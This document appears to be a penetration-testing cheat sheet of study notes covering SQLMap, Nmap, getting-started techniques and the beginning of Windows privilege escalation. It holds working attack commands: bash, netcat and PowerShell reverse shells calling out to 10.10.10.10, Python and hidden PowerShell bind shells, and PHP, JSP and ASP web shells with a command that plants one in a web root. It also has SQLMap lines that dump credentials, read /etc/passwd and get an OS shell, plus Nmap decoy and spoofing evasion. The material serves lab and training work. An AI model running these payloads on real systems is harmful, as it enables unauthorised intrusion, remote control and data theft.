# SQLMap Essentials

- **SQLMap Overview** : `python sqlmap.py -u 'http://inlanefreight.htb/page.php?id=5'` , `sqlmap -hh`
- **Getting Started with SQLMap** : `sqlmap -u "http://www.example.com/vuln.php?id=1" --batch`
- **SQLMap Output Description** :
- **Running SQLMap on an HTTP Request** : `sqlmap 'http://www.example.com/?id=1' -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0' -H 'Accept: image/webp,*/*' -H 'Accept-Language: en-US,en;q=0.5' --compressed -H 'Connection: keep-alive' -H 'DNT: 1'` , `sqlmap 'http://www.example.com/' --data 'uid=1&name=test'` , `sqlmap 'http://www.example.com/' --data 'uid=1&name=test' -p uid` , `sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'` , `sqlmap -r req.txt` , `sqlmap -u www.target.com --data='id=1' --method PUT` , `sqlmap ... -H='Cookie:PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'`
- **Handling SQLMap Errors** : `sqlmap -u "http://www.target.com/vuln.php?id=1" --batch -t /tmp/traffic.txt` , `sqlmap -u "http://www.target.com/vuln.php?id=1" -v 6 --batch`
- **Attack Tuning** : `sqlmap -u "www.example.com/?q=test" --prefix="%'))" --suffix="-- -"` , `sqlmap -u www.example.com/?id=1 -v 3 --level=5` , `sqlmap -u www.example.com/?id=1 --level=5 --risk=3`
- **Database Enumeration** : `sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba` , `sqlmap -u "http://www.example.com/?id=1" --tables -D testdb` , `sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb` , `sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb -C name,surname` , `sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --start=2 --stop=3` , `sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --where="name LIKE 'f%'"` , `--dump-all --exclude-sysdbs`
- **Advanced Database Enumeration** : `sqlmap -u "http://www.example.com/?id=1" --schema` , `sqlmap -u "http://www.example.com/?id=1" --search -T user` , `sqlmap -u "http://www.example.com/?id=1" --search -C pass` , `sqlmap -u "http://www.example.com/?id=1" --dump -D master -T users` , `sqlmap -u "http://www.example.com/?id=1" --passwords --batch` , `sqlmap -u "http://www.example.com/?id=1" --all --batch`
- **Bypassing Web Application Protections** : `sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token"` , `sqlmap -u "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch -v 5 | grep URI` , `sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id).hexdigest()" --batch -v 5 | grep URI`
- **OS Exploitation** : `sqlmap -u "http://www.example.com/case1.php?id=1" --is-dba` , `sqlmap -u "http://www.example.com/?id=1" --file-read "/etc/passwd"` , `sqlmap -u "http://www.example.com/?id=1" --file-write "shell.php" --file-dest "/var/www/html/shell.php"` , `sqlmap -u "http://www.example.com/?id=1" --os-shell` , `sqlmap -u "http://www.example.com/?id=1" --os-shell --technique=E`


# Network Enumeration With Nmap

- **Introduction to Nmap** : `nmap --help` , `sudo nmap -sS localhost`
- **Host Discovery** : `sudo nmap 10.129.2.0/24 -sn -oA tnet | grep for | cut -d" " -f5` , `sudo nmap -sn -oA tnet -iL hosts.lst | grep for | cut -d" " -f5` , `sudo nmap -sn -oA tnet 10.129.2.18 10.129.2.19 10.129.2.20 | grep for | cut -d" " -f5` , `sudo nmap -sn -oA tnet 10.129.2.18-20 | grep for | cut -d" " -f5` , `sudo nmap 10.129.2.18 -sn -oA host` , `sudo nmap 10.129.2.18 -sn -oA host -PE --packet-trace` , `sudo nmap 10.129.2.18 -sn -oA host -PE --reason` , `sudo nmap 10.129.2.18 -sn -oA host -PE --packet-trace --disable-arp-ping`
- **Host and Port Scanning** : `sudo nmap 10.129.2.28 --top-ports=10` , `sudo nmap 10.129.2.28 -p 21 --packet-trace -Pn -n --disable-arp-ping` , `sudo nmap 10.129.2.28 -p 443 --packet-trace --disable-arp-ping -Pn -n --reason -sT` , `sudo nmap 10.129.2.28 -p 139 --packet-trace -n --disable-arp-ping -Pn` , `sudo nmap 10.129.2.28 -F -sU` , `sudo nmap 10.129.2.28 -sU -Pn -n --disable-arp-ping --packet-trace -p 137 --reason` , `sudo nmap 10.129.2.28 -sU -Pn -n --disable-arp-ping --packet-trace -p 100 --reason` , `sudo nmap 10.129.2.28 -Pn -n --disable-arp-ping --packet-trace -p 445 --reason -sV`
- **Saving the Results** : `sudo nmap 10.129.2.28 -p- -oA target` , `xsltproc target.xml -o target.html`
- **Service Enumeration** : `sudo nmap 10.129.2.28 -p- -sV` , `sudo nmap 10.129.2.28 -p- -sV --stats-every=5s` , `sudo nmap 10.129.2.28 -p- -sV -v` , `sudo nmap 10.129.2.28 -p- -sV -Pn -n --disable-arp-ping --packet-trace` , `sudo tcpdump -i eth0 host 10.10.14.2 and 10.129.2.28`
- **Nmap Scripting Engine** : `sudo nmap <target> -sC` , `sudo nmap <target> --script <category>` , `sudo nmap <target> --script <script-name>,<script-name>,...` , `sudo nmap 10.129.2.28 -p 80 -sV --script vuln`
- **Performance** : `sudo nmap 10.129.2.0/24 -F` , `sudo nmap 10.129.2.0/24 -F --initial-rtt-timeout 50ms --max-rtt-timeout 100ms` , `sudo nmap 10.129.2.0/24 -F | grep "/tcp" | wc -l` , `sudo nmap 10.129.2.0/24 -F --max-retries 0 | grep "/tcp" | wc -l` , `sudo nmap 10.129.2.0/24 -F -oN tnet.default` , `sudo nmap 10.129.2.0/24 -F -oN tnet.minrate300 --min-rate 300` , `sudo nmap 10.129.2.0/24 -F -oN tnet.T5 -T 5`
- **Firewall and IDS/IPS Evasion** : `sudo nmap 10.129.2.28 -p 21,22,25 -sS -Pn -n --disable-arp-ping --packet-trace` , `sudo nmap 10.129.2.28 -p 21,22,25 -sA -Pn -n --disable-arp-ping --packet-trace` , `sudo nmap 10.129.2.28 -p 80 -sS -Pn -n --disable-arp-ping --packet-trace -D RND:5` , `sudo nmap 10.129.2.28 -n -Pn -p445 -O` , `sudo nmap 10.129.2.28 -n -Pn -p 445 -O -S 10.129.2.200 -e tun0` , `sudo nmap 10.129.2.28 -p50000 -sS -Pn -n --disable-arp-ping --packet-trace` , `sudo nmap 10.129.2.28 -p50000 -sS -Pn -n --disable-arp-ping --packet-trace --source-port 53` , `ncat -nv --source-port 53 10.129.2.28 50000`



# Getting Started

- **Basic Tools:** SSH, Netcat, Tmux, Vim
- **Service Scanning:** Nmap : `nmap -sV -sC -p- 10.129.42.253`, `locate scripts/citrix`, `nmap --script <script name> -p<port> <host>`, `nc -nv 10.129.42.253 21`, `nmap -sC -sV -p21 10.129.42.253`, `ftp -p 10.129.42.253`, `nmap --script smb-os-discovery.nse -p445 10.10.10.40`, `nmap -A -p445 10.129.42.253`, `smbclient -N -L \\\\10.129.42.253`, `smbclient \\\\10.129.42.253\\users`, `smbclient -U bob \\\\10.129.42.253\\users`, `snmpwalk -v 2c -c public 10.129.42.253 1.3.6.1.2.1.1.5.0`, `snmpwalk -v 2c -c private  10.129.42.253`, `onesixtyone -c dict.txt 10.129.42.254`
- **Web Enumeration:** Gobuster: `gobuster dir -u http://10.10.10.121/ -w /usr/share/seclists/Discovery/Web-Content/common.txt`, `git clone https://github.com/danielmiessler/SecLists`, `gobuster dns -d inlanefreight.com -w /usr/share/SecLists/Discovery/DNS/namelist.txt`, Banner Grabbing:`curl -IL https://www.inlanefreight.com`, `whatweb 10.10.10.121`, `whatweb --no-errors 10.10.10.0/24`, Certificates, robots.txt, source code
- **Public Exploits:** `sudo apt install exploitdb -y`, `searchsploit openssh 7.2`, `msfconsole`
- **Types of Shells:** `nc -lvnp 1234`, `ip a`
Reverse Shell Command: `bash -c 'bash -i >& /dev/tcp/10.10.10.10/1234 0>&1'`, `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 1234 >/tmp/f` , [payloadofallthings](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/),
```
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',1234);$s = $client.GetStream();[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0, $i);$sb = (iex $data 2>&1 | Out-String );$sb2 = $sb + 'PS ' + (pwd).Path + '> ';$sbt = ([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$client.Close()"
```
Bind Shell Command : [payloadofallthings](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-bind-cheatsheet/), `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc -lvp 1234 >/tmp/f`, 
```
python -c 'exec("""import socket as s,subprocess as sp;s1=s.socket(s.AF_INET,s.SOCK_STREAM);s1.setsockopt(s.SOL_SOCKET,s.SO_REUSEADDR, 1);s1.bind(("0.0.0.0",1234));s1.listen(1);c,a=s1.accept();\nwhile True: d=c.recv(1024).decode();p=sp.Popen(d,shell=True,stdout=sp.PIPE,stderr=sp.PIPE,stdin=sp.PIPE);c.sendall(p.stdout.read()+p.stderr.read())""")'
```
```
powershell -NoP -NonI -W Hidden -Exec Bypass -Command $listener = [System.Net.Sockets.TcpListener]1234; $listener.start();$client = $listener.AcceptTcpClient();$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + " ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close();
```
Upgrading tty: `python -c 'import pty; pty.spawn("/bin/bash")'`, `stty raw -echo`, `fg`, `echo $TERM`, `stty size`, `export TERM=xterm-256color`, `stty rows 67 columns 318`
Web Shell: `<?php system($_REQUEST["cmd"]); ?>`, `<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>`, `<% eval request("cmd") %>`, Apache - `/var/www/html/`, Nginx - `/usr/local/nginx/html/`, IIS - `c:\inetpub\wwwroot\`, XAMPP - `C:\xampp\htdocs\`, `echo '<?php system($_REQUEST["cmd"]); ?>' > /var/www/html/shell.php`, `curl http://SERVER_IP:PORT/shell.php?cmd=id`

- **Privilege Escalation:** [HackTricks](https://book.hacktricks.xyz/), [Linux](https://book.hacktricks.wiki/en/linux-hardening/linux-privilege-escalation-checklist.html), [Windows](https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html), [linux-poat](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md), [Windows-poat](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
Enumeration Scripts: *Linux* - [LinEnum](https://github.com/rebootuser/LinEnum.git), [linuxprivchecker](https://github.com/sleventyeleven/linuxprivchecker), *Windows* - [Seatbelt](https://github.com/GhostPack/Seatbelt), [JAWS](https://github.com/411Hall/JAWS)  -- [Privilege Escalation Awesome Scripts SUITE (PEASS)](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) -- [GTFOBins](https://gtfobins.github.io/), [LOLBAS](https://lolbas-project.github.io/#)

- **Transferring Files:** `python3 -m http.server 8000`, `wget http://10.10.14.1:8000/linenum.sh`, `curl http://10.10.14.1:8000/linenum.sh -o linenum.sh`, `scp linenum.sh user@remotehost:/tmp/linenum.sh`, `base64 shell -w 0`, `echo f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAA... <SNIP> ...lIuy9iaW4vc2gAU0iJ51JXSInmDwU | base64 -d > shell`, `echo f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAA... <SNIP> ...lIuy9iaW4vc2gAU0iJ51JXSInmDwU | base64 -d > shell`, `file shell`, `md5sum shell`

- **Starting Out:** Vulnerable Machines/Applications: [OWASP Juice Shop](https://owasp.org/www-project-juice-shop/), [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2-exploitability-guide/), [Metasploitable 3](https://github.com/rapid7/metasploitable3) - [ms3](https://github.com/rapid7/metasploitable3/wiki/Vulnerabilities), [DVWA](https://github.com/digininja/DVWA)
YouTube Channels: [IppSec](https://www.youtube.com/channel/UCa6eh7gCkpPo5XXUDfygQQA), [VbScrub](https://www.youtube.com/channel/UCpoyhjwNIWZmsiKNKpsMAQQ), [STOK](https://www.youtube.com/channel/UCQN2DsjnYH60SFBIA6IkNwg), [LiveOverflow](https://www.youtube.com/channel/UClcE-kVhqyiHCcjYwcpfj9w)
Blogs: [0xdf hacks stuff](https://0xdf.gitlab.io/)
Tutorial Websites: [Under The Wire](https://underthewire.tech/wargames), [Over The Wire](https://overthewire.org/wargames/), 


# Windows Privilege Escalation

#### Situational Awareness
```
ipconfig /all
```
```
arp -a
```
```
route print
```
```
Get-MpComputerStatus
```
```
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
```
```
Get-AppLockerPolicy -Local | Test-AppLockerPolicy -path C:\Windows\System32\cmd.exe -User Everyone
```
```
# 1. Get the local AppLocker policy
$LocalPolicy = Get-AppLockerPolicy -Local

# 2. Scan a directory and find all blocked .exe files
Get-ChildItem -Path "C:\Windows\System32" -Filter *.exe -Recurse -ErrorAction SilentlyContinue | 
    ForEach-Object {
        $Test = $LocalPolicy | Test-AppLockerPolicy -Path $_.FullName -User Everyone
        if ($Test.PolicyDecision -eq "Denied") {
            [PSCustomObject]@{
                FileName       = $_.Name
                FullPath       = $_.FullName
                PolicyDecision = $Test.PolicyDecision
                MatchingRule   = $Test.MatchingRule
            }
        }
    } | Format-Table -AutoSize
```

#### Initial Enumeration






































